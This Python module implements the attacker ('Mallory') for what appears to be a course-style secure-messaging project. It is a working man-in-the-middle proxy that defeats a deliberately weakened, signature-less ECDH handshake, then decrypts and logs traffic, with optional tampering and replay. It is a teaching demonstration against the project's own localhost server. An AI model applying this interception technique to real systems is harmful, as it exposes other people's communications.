"""
treasury/mallory.py

Member D's attack module for the "Zero Knowledge" treasury project.

A1 (Milestone 1): MITM proxy exploiting `--weak unsigned-handshake`, which
makes the SERVER skip checking the member's step-3 signature, and the
MEMBER skip checking the server's step-2 signature. With both checks off,
Mallory can sit in the middle of the 3-message handshake in section 1 of
WIRE_PROTOCOL.md and nobody notices.

Run:
    python -m treasury.mallory --attack A1 --weak unsigned-handshake

THE HANDSHAKE, AS SPECIFIED IN docs/WIRE_PROTOCOL.md
-----------------------------------------------------
    1  member -> server : {"cert": <member cert>, "X": <hex P-256 point>}
    2  server -> member : {"cert": <server cert>, "Y": <hex point>, "sig": <hex>}
    3  member -> server : {"sig": <hex>}

    step 2 sig = server's ECDSA signature over ["hs-server", GROUP, name, X, Y]
    step 3 sig = member's ECDSA signature over ["hs-member", GROUP, name, X, Y]

HOW MALLORY PLAYS BOTH ROLES AT ONCE
--------------------------------------
She holds TWO separate TCP connections and TWO separate P-256 keypairs,
one per connection -- she is never relaying the *same* DH material, she's
running two independent handshakes and bridging them:

  Connection A (listen on :6000) -- M1 connects here thinking it's the
  server. Mallory plays the SERVER role on this connection.

  Connection B (Mallory connects out to 127.0.0.1:5050) -- the real
  server. Mallory plays the MEMBER role on this connection, presenting
  M1's REAL certificate (which she just captured a moment ago on
  Connection A) together with her OWN ephemeral X.

Sequence for one victim:
  1. Recv M1's real step-1 message on Connection A (her real cert + X).
  2. Open Connection B, replay that cert with Mallory's OWN fresh X to the
     real server (step 1 on Connection B).
  3. Real server answers with step 2 on Connection B: its REAL
     certificate, its REAL Y, and a signature that's actually genuine
     (the server has no reason to think anything is wrong yet).
  4. Mallory now has a 100%-real server certificate in hand. She uses it,
     with her OWN second fresh key, to answer M1's step 1 on Connection A:
     step 2 = {"cert": <the real cert she just got>, "Y": <her own Y>,
     "sig": ""}. In weak mode M1 doesn't check "sig", so this is accepted.
  5. M1 answers with step 3 on Connection A (possibly a real signature,
     possibly empty if M1 is weak too) -- Mallory doesn't need it to be
     valid, she just needs the handshake to finish.
  6. Mallory finishes her own step 3 on Connection B with the real server
     (sig="" -- the server is weak, so it won't check it either).
  7. Two handshakes are now done. Mallory derived ONE shared secret with
     M1 and a DIFFERENT shared secret with the real server. She relays
     encrypted frames between the two connections, decrypting with one
     channel and re-encrypting with the other -- reading everything in
     clear in between.

In SECURE mode (no --weak on server/member), step 4 above is exactly
where it breaks: M1's do_handshake() checks "sig" on the step-2 message
and raises HandshakeError("server signature INVALID/MISSING") immediately,
because Mallory has no way to produce a real signature from the server's
private key. That's the fix you demonstrate in step 4 of the live demo.
"""

import argparse
import json
import socket
import threading

from cryptography.hazmat.primitives.asymmetric import ec

from .requests import CONTROL_OPS, REQUEST_FIELDS
from .config import (GROUP, HOST, SERVER_PORT, MALLORY_PORT, SOCKET_TIMEOUT_SECONDS,
                     validate_group, WEAKNESS_NAMES)
from .encoding import short, short_sig
from .framing import send_json, recv_json, send_bytes, recv_bytes, ProtocolError
from .channel import (
    generate_p256_keypair,
    public_key_to_hex,
    public_key_from_hex,
    derive_directional_keys,
    SecureChannel,
    ChannelError,
)
from .logging_utils import get_logger


# ---------------------------------------------------------------------------
# Logging: use the project's own get_logger(), same as every other program --
# but NOT at import time. Importing this module (e.g. from tests/test_mallory.py
# during `python -m unittest discover`) must never touch mallory.log on disk --
# that's what was causing unit-test lines and old runs to pile up in the same
# log file across unrelated process invocations. LOG starts as a bare,
# unconfigured logger (silent -- no handlers, so .info()/.warning() calls from
# tests are harmless no-ops) and is only upgraded to the real file+console
# logger inside run_a1(), i.e. only when an actual attack is being run.
# ---------------------------------------------------------------------------
import logging as _stdlib_logging
LOG = _stdlib_logging.getLogger("mallory")
LOG.addHandler(_stdlib_logging.NullHandler())


class MalloryError(Exception):
    """Raised when Mallory's own fake handshake can't complete (e.g. the
    victim or the server is running in secure mode and rejects her)."""


# ---------------------------------------------------------------------------
# Step 1-3 of the handshake, played from BOTH sides.
# ---------------------------------------------------------------------------

def play_server_role_step1_recv(member_conn: socket.socket):
    """Receive M1's real step-1 message on the member-facing connection."""
    msg = recv_json(member_conn)
    if msg is None:
        raise MalloryError("member connection closed before sending step 1")
    if not isinstance(msg, dict) or "cert" not in msg or "X" not in msg:
        raise MalloryError(f"malformed step-1 message from member: {msg}")

    m1_cert = msg["cert"]
    m1_X_hex = msg["X"]
    if not isinstance(m1_cert, dict):
        raise MalloryError(f"malformed step-1 message: 'cert' is not an object ({m1_cert!r})")
    name = m1_cert.get("name", "?")
    LOG.info("[A1][member-side] step 1 RECEIVED: name=%s X=%s cert_sig=%s",
              name, short(m1_X_hex), short_sig(m1_cert.get("sig", "")))
    return m1_cert, m1_X_hex, name


def play_member_role_step1_send(server_conn: socket.socket, m1_cert: dict, my_X_hex: str):
    """Mallory, pretending to be M1, sends step 1 to the real server --
    M1's REAL certificate, but MALLORY'S OWN ephemeral X."""
    send_json(server_conn, {"cert": m1_cert, "X": my_X_hex})
    LOG.info("[A1][server-side] step 1 SENT (impersonating %s): X_mallory=%s",
              m1_cert.get("name", "?"), short(my_X_hex))


def play_member_role_step2_recv(server_conn: socket.socket):
    """Receive the REAL server's step-2 reply -- genuinely valid, since the
    server has no reason yet to think this isn't really M1."""
    msg = recv_json(server_conn)
    if msg is None:
        raise MalloryError("real server closed the connection before step 2 "
                            "(it likely rejected the certificate/X we sent)")
    if not isinstance(msg, dict) or "cert" not in msg or "Y" not in msg:
        raise MalloryError(f"malformed step-2 message from real server: {msg}")

    real_server_cert = msg["cert"]
    real_Y_hex = msg["Y"]
    real_sig = msg.get("sig", "")
    LOG.info("[A1][server-side] step 2 RECEIVED from REAL server: "
              "cert_name=%s Y=%s sig=%s (this certificate is genuine)",
              real_server_cert.get("name", "?"), short(real_Y_hex), short_sig(real_sig))
    return real_server_cert, real_Y_hex


def play_server_role_step2_send(member_conn: socket.socket, real_server_cert: dict, my_Y_hex: str):
    """Mallory answers M1's step 1 using the REAL server's certificate
    (genuine!) but HER OWN Y, and no valid signature. In weak mode M1
    accepts this without checking "sig" at all."""
    send_json(member_conn, {"cert": real_server_cert, "Y": my_Y_hex, "sig": ""})
    LOG.warning("[A1][member-side] step 2 SENT to M1: real server cert + "
                "Y_mallory=%s + EMPTY signature -- this is the forgery", short(my_Y_hex))


def play_server_role_step3_recv(member_conn: socket.socket):
    """Receive M1's step-3 reply. We don't need this signature to be
    valid for anything -- we just need the message to arrive so M1's
    handshake finishes and starts sending encrypted frames."""
    msg = recv_json(member_conn)
    if msg is None:
        raise MalloryError(
            "member connection closed before step 3 -- in secure mode this "
            "is exactly where M1 should bail out with "
            "'server signature INVALID/MISSING' (see member.py do_handshake)"
        )
    sig = msg.get("sig", "") if isinstance(msg, dict) else ""
    LOG.info("[A1][member-side] step 3 RECEIVED from M1: sig=%s", short_sig(sig) or "(empty)")
    return sig


def play_member_role_step3_send(server_conn: socket.socket):
    """Mallory finishes her fake-member handshake with the real server.
    She has no way to sign as M1, so she sends an empty signature -- this
    only works because the real server is also running --weak
    unsigned-handshake and skips checking it."""
    send_json(server_conn, {"sig": ""})
    LOG.warning("[A1][server-side] step 3 SENT to real server: EMPTY "
                "signature (works only because the server is weak)")


# ---------------------------------------------------------------------------
# One full victim connection: do both fake handshakes, then relay.
# ---------------------------------------------------------------------------

def handle_one_connection(member_conn: socket.socket, member_addr, server_host: str, server_port: int,
                           tamper_field: str | None, tamper_value, replay_nth: int | None = None):
    LOG.info("=== New connection from %s -- starting A1 MITM ===", member_addr)

    # A client that connects and sends nothing (a port scanner, a stray
    # curl, a dropped connection) must not hang this thread forever --
    # bound every handshake-phase read. Reset to blocking once the
    # handshake succeeds and we move into the long-lived relay phase.
    member_conn.settimeout(SOCKET_TIMEOUT_SECONDS)

    server_conn = None  # so the except block below can safely check this
    try:
        # ---- Step 1: get M1's real cert + X ----
        m1_cert, m1_X_hex, member_name = play_server_role_step1_recv(member_conn)

        # ---- Open connection B to the real server, impersonate M1 ----
        # (also covers "server not running": connect() itself raises
        # ConnectionRefusedError, a subclass of OSError, caught below)
        server_conn = socket.create_connection((server_host, server_port),
                                                 timeout=SOCKET_TIMEOUT_SECONDS)
        server_conn.settimeout(SOCKET_TIMEOUT_SECONDS)

        mallory_to_server_priv = generate_p256_keypair()
        X_mallory_hex = public_key_to_hex(mallory_to_server_priv.public_key())
        play_member_role_step1_send(server_conn, m1_cert, X_mallory_hex)

        real_server_cert, real_Y_hex = play_member_role_step2_recv(server_conn)

        # ---- Answer M1's step 1 using the real cert + Mallory's own Y ----
        mallory_to_member_priv = generate_p256_keypair()
        Y_mallory_hex = public_key_to_hex(mallory_to_member_priv.public_key())
        play_server_role_step2_send(member_conn, real_server_cert, Y_mallory_hex)

        # ---- M1's step 3 (may raise MalloryError in secure mode -- that's the fix working) ----
        play_server_role_step3_recv(member_conn)

        # ---- Finish the fake-member handshake with the real server ----
        play_member_role_step3_send(server_conn)

    except (MalloryError, OSError, ProtocolError, ValueError, AttributeError, KeyError) as exc:
        # Covers: malformed/garbage frames (ProtocolError, ValueError), a
        # non-dict or missing field somewhere we didn't explicitly check
        # (AttributeError, KeyError), the member or real server dropping
        # the connection or timing out (OSError, which socket.timeout is
        # a subclass of), and our own MalloryError for a clean rejection.
        # Whatever the cause, Mallory logs it, closes both sockets, and
        # the accept loop in run_a1() keeps serving the NEXT connection --
        # one bad client must never take down the whole listener.
        LOG.error("[A1] connection from %s did not complete its handshake (%s): %s",
                  member_addr, type(exc).__name__, exc)
        if server_conn is not None:
            try:
                server_conn.close()
            except OSError:
                pass
        try:
            member_conn.close()
        except OSError:
            pass
        return

    # Handshake succeeded on both legs -- switch to blocking mode for the
    # long-lived relay phase; frames can legitimately take a while to arrive.
    member_conn.settimeout(None)
    server_conn.settimeout(None)

    # ---- Derive the two independent sets of channel keys ----
    real_Y_point = public_key_from_hex(real_Y_hex)
    shared_secret_with_server = mallory_to_server_priv.exchange(ec.ECDH(), real_Y_point)
    m2s_key, s2m_key = derive_directional_keys(shared_secret_with_server, member_name,
                                                X_mallory_hex, real_Y_hex)
    # Mallory is playing MEMBER on this leg: send with member->server key, receive with server->member key.
    channel_to_server = SecureChannel(send_key=m2s_key, receive_key=s2m_key)

    m1_X_point = public_key_from_hex(m1_X_hex)
    shared_secret_with_member = mallory_to_member_priv.exchange(ec.ECDH(), m1_X_point)
    m2s_key2, s2m_key2 = derive_directional_keys(shared_secret_with_member, member_name,
                                                  m1_X_hex, Y_mallory_hex)
    # Mallory is playing SERVER on this leg: send with server->member key, receive with member->server key.
    channel_to_member = SecureChannel(send_key=s2m_key2, receive_key=m2s_key2)

    LOG.info("[A1] Both fake handshakes complete for %s. Two independent "
              "AES-256-GCM channels established -- M1 and the real server "
              "each believe they're talking directly to each other.", member_name)

    stop_event = threading.Event()
    t1 = threading.Thread(
        target=relay, name="member->server",
        args=(member_conn, channel_to_member, server_conn, channel_to_server,
              "M1 -> Mallory -> server", stop_event, tamper_field, tamper_value, replay_nth),
    )
    t2 = threading.Thread(
        target=relay, name="server->member",
        args=(server_conn, channel_to_server, member_conn, channel_to_member,
              "server -> Mallory -> M1", stop_event, None, None, None),
    )
    t1.start()
    t2.start()

    # Wait for EITHER direction to end (clean close, error, or the peer
    # disconnecting) rather than both -- the other thread is almost always
    # still blocked inside recv_bytes() on a socket nobody has touched yet.
    stop_event.wait()

    # Closing (and shutting down first, so a blocking recv() unblocks
    # immediately rather than waiting on OS-level keepalive/timeout defaults)
    # both sockets right now is what makes the *other* thread's blocked
    # recv_bytes() return immediately with an error, instead of hanging for
    # ~10s or longer.
    for sock in (member_conn, server_conn):
        try:
            sock.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass
        try:
            sock.close()
        except OSError:
            pass

    t1.join(timeout=2)
    t2.join(timeout=2)

    LOG.info("=== Connection from %s finished ===", member_addr)


def is_request_frame(obj) -> bool:
    """A request frame is the request itself: exactly {"op", "seq", "body", "sig"}
    with an op that is not a control op."""
    return (isinstance(obj, dict) and set(obj) == REQUEST_FIELDS
            and isinstance(obj["op"], str) and obj["op"] not in CONTROL_OPS)


def _coerce_like(original, raw_cli_value: str):
    """Best-effort: make --tamper-value (always a str from argparse) match
    the ORIGINAL field's type, so the tamper demo changes only the value,
    not the type."""
    if isinstance(original, bool):
        return raw_cli_value.strip().lower() in ("1", "true", "yes", "on")
    if isinstance(original, int):
        try:
            return int(raw_cli_value)
        except ValueError:
            return raw_cli_value
    if isinstance(original, float):
        try:
            return float(raw_cli_value)
        except ValueError:
            return raw_cli_value
    return raw_cli_value


# ---------------------------------------------------------------------------
# The relay loop: decrypt on one channel, log, (optionally tamper), and
# re-encrypt on the other channel's SEND key. Encrypted frames are raw
# bytes (nonce || ciphertext+tag) per section 2 of WIRE_PROTOCOL.md, sent
# with framing.send_bytes/recv_bytes -- NOT send_json/recv_json.
# ---------------------------------------------------------------------------

def relay(src_sock, src_channel: SecureChannel, dst_sock, dst_channel: SecureChannel,
          direction_label: str, stop_event: threading.Event,
          tamper_field: str | None, tamper_value, replay_nth: int | None = None):
    """
    replay_nth: for capture 6 (6_replayed_frame). If set, after forwarding
    the Nth frame in THIS direction normally, Mallory immediately sends the
    exact same already-encrypted bytes to dst_sock a SECOND time, unchanged.
    The destination's SecureChannel.decrypt() will see the same nonce
    counter it already consumed and raise ChannelError, closing the
    connection -- that's the replay protection this capture exists to show.
    """
    frame_index = 0
    while not stop_event.is_set():
        try:
            frame = recv_bytes(src_sock)
        except (ProtocolError, OSError, ConnectionError) as exc:
            LOG.info("[A1] %s: connection closed/errored (%s)", direction_label, exc)
            stop_event.set()
            return
        if frame is None:
            LOG.info("[A1] %s: peer closed the connection", direction_label)
            stop_event.set()
            return

        try:
            plaintext_bytes = src_channel.decrypt(frame)
        except ChannelError as exc:
            # This is the server/member's own replay-protection (bad nonce
            # counter) or an auth-tag failure. Mallory can't fix this --
            # she just logs it and tears the whole relay down, exactly
            # like the real endpoints would.
            LOG.error("[A1] %s: ChannelError while decrypting (%s) -- "
                      "closing both legs", direction_label, exc)
            stop_event.set()
            return

        try:
            obj = json.loads(plaintext_bytes.decode("utf-8"))
        except (UnicodeDecodeError, json.JSONDecodeError):
            obj = None

        LOG.info("[A1][PLAINTEXT] %s | op=%s | full=%s",
                  direction_label, obj.get("op") if isinstance(obj, dict) else "?", obj)

        out_bytes = plaintext_bytes
        if tamper_field and is_request_frame(obj):
            # Demonstrates "Mallory cannot alter the signed request": we
            # mutate the body but keep the ORIGINAL signature. The sig was
            # computed over the untampered transcript, so the server's
            # signature check (section 2, "Signed request") must reject it.
            body = obj["body"] if isinstance(obj["body"], dict) else {}
            if tamper_field in body:
                old_value = body[tamper_field]
                # --tamper-value always arrives as a string from argparse;
                # coerce it to match the ORIGINAL field's type so e.g.
                # "amount" stays an int (5000) instead of becoming the
                # string "5000" -- a type change alone could make the
                # request fail validation for a reason that has nothing to
                # do with the signature, which would muddy the demo.
                new_value = _coerce_like(old_value, tamper_value)
                body[tamper_field] = new_value
                LOG.warning(
                    "[A1][TAMPER ATTEMPT] changed request.body.%s from %r to %r "
                    "WITHOUT re-signing -- expect the server to reject this "
                    "with request-result ok=false",
                    tamper_field, old_value, new_value,
                )
                out_bytes = json.dumps(obj).encode("utf-8")

        frame_index += 1
        try:
            dst_channel_frame = dst_channel.encrypt(out_bytes)
            send_bytes(dst_sock, dst_channel_frame)

            if replay_nth is not None and frame_index == replay_nth:
                LOG.warning(
                    "[A1][REPLAY] resending frame #%d verbatim (same nonce, "
                    "same ciphertext) -- expect the receiver to close the "
                    "connection on the repeated counter", frame_index,
                )
                send_bytes(dst_sock, dst_channel_frame)  # literally the same bytes again
        except (ProtocolError, OSError, ConnectionError) as exc:
            LOG.info("[A1] %s: failed to forward (%s)", direction_label, exc)
            stop_event.set()
            return


# ---------------------------------------------------------------------------
# CLI entry point.
# ---------------------------------------------------------------------------

def run_a1(listen_host: str, listen_port: int, server_host: str, server_port: int,
           tamper_field: str | None, tamper_value, replay_nth: int | None = None):
    global LOG
    LOG = get_logger("mallory")  # upgrade from the silent placeholder to the
                                  # real file+console logger -- only now, for
                                  # an actual attack run, not on mere import.

    listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind((listen_host, listen_port))
    listener.listen()

    LOG.info("[A1] Mallory listening on %s:%s (group=%s), will impersonate "
              "whoever connects to the real server at %s:%s",
              listen_host, listen_port, GROUP, server_host, server_port)

    try:
        while True:
            member_conn, member_addr = listener.accept()
            handle_one_connection(member_conn, member_addr, server_host, server_port,
                                   tamper_field, tamper_value, replay_nth)
    except KeyboardInterrupt:
        LOG.info("[A1] Mallory shutting down (Ctrl+C).")
    finally:
        listener.close()


def main():
    parser = argparse.ArgumentParser(description="Mallory: attacker program for the Zero Knowledge treasury project.")
    parser.add_argument("--attack", required=True, choices=["A1", "A2", "A3", "A4", "A5", "A6", "A7"])
    parser.add_argument("--weak", required=True, choices=sorted(WEAKNESS_NAMES))
    parser.add_argument("--listen-host", default=HOST)
    parser.add_argument("--listen-port", type=int, default=MALLORY_PORT)
    parser.add_argument("--server-host", default=HOST)
    parser.add_argument("--server-port", type=int, default=SERVER_PORT)
    parser.add_argument("--tamper-field", default=None,
                         help="Optional: name of a field inside request.body to mutate "
                              "in flight, without re-signing, to demonstrate that a "
                              "tampered-but-not-resigned request gets rejected by the server.")
    parser.add_argument("--tamper-value", default=None,
                         help="New value to set --tamper-field to (string; cast as needed in your demo).")
    parser.add_argument("--replay-nth", type=int, default=None,
                         help="For capture 6: resend the Nth member->server frame a second time, "
                              "verbatim, to demonstrate the receiver's nonce-counter check.")
    args = parser.parse_args()
    validate_group()  # same safety check every other entry point runs first

    if args.attack == "A1":
        if args.weak != "unsigned-handshake":
            LOG.warning("A1 normally targets --weak unsigned-handshake, got --weak %s", args.weak)
        run_a1(args.listen_host, args.listen_port, args.server_host, args.server_port,
               args.tamper_field, args.tamper_value, args.replay_nth)
    else:
        LOG.error("Attack %s is out of scope for now -- skip per the current sprint plan.", args.attack)
        raise SystemExit(1)


if __name__ == "__main__":
    main()
